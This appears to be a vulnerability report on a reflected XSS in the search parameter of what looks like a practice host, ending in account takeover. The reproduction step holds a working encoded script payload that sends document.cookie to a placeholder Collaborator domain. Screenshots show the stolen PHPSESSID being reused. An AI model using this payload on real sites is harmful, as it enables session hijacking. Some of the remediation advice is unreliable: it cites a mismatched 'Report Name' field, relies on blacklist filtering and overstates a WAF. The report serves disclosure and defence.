## Title
Reflected XSS to Account Takeover

## Description
**Affected URL:** https://pixeleet.pwnedbox.site/

The application's search functionality reflects user-controlled input from the search parameter into the response without sufficient output encoding. This allows JavaScript or HTML injection through a crafted search URL.

During testing, a crafted payload triggered an external request to Burp Collaborator. The captured HTTP request included the application's PHPSESSID cookie, demonstrating potential session-cookie exposure.

## Steps to Reproduce

1. Open the following URL directly in the browser, replacing `YOUR-COLLABORATOR-DOMAIN` with your generated Burp Collaborator domain: https://pixeleet.pwnedbox.site/index.php?search=%22%3E%3Cscript%3Edocument.write(%27%3Cimg%20src%3Dhttps%3A%2F%2FYOUR-COLLABORATOR-DOMAIN%2F%3Fc%3D%27%2Bdocument.cookie)%3C%2Fscript%3E
2. Observe that the injected payload is processed through the search functionality.
3. Check Burp Collaborator for the resulting interaction.
4. Inspect the captured HTTP request and verify that the `PHPSESSID` cookie was included in the request.
5. Review the screenshots showing the reflected search input and Collaborator interaction.

## POC (Proof of Concept)

**Screenshot 1:** Search functionality and the `search` parameter.

<img width="1918" height="1011" alt="image" src="https://github.com/user-attachments/assets/2d4a39ce-4c87-47e8-a01f-579630a9bd9f" />

**Screenshot 2:** Crafted search payload prepared in the browser.

<img width="1918" height="1022" alt="image" src="https://github.com/user-attachments/assets/d13e921a-21ab-4129-aee1-3735aa67b73e" />

**Screenshot 3:** Burp Collaborator receives DNS and HTTP interactions.

<img width="1918" height="1020" alt="image" src="https://github.com/user-attachments/assets/5855fc0b-bacc-4c55-ba7c-61781f674e49" />

**Screenshot 4:** Captured HTTP request and inserted the `PHPSESSID` cookie of victim which we get in collaborator.

<img width="1918" height="1020" alt="image" src="https://github.com/user-attachments/assets/00f6e79f-cc7d-491c-8acc-41734eb181e9" />

**Screenshot 5:** Logged-in page showing of victim profile.

<img width="1918" height="1020" alt="image" src="https://github.com/user-attachments/assets/39cffa1d-6369-4d2b-94ed-5848a877ad90" />


## Impact
- It allows attackers to hijack user session
- It potentially leads to full account takeover
- It allows to perform  unauthorized actions within the vulnerable application

## Remediation
- Filter out HTML tags like: `<script>`, `<img>`, `<svg>` from the Report Name field before saving anything to the database
- Filter out JavaScript methods like: `alert()`, `confirm()`, `prompt()` so even if a tag slips through the method won't execute
- If you're using PHP then use `htmlspecialchars()` function before rendering any user input back to the page
- Use Cloudflare as they have so many WAF rules that almost all XSS payloads will be blocked automatically before even reaching the server
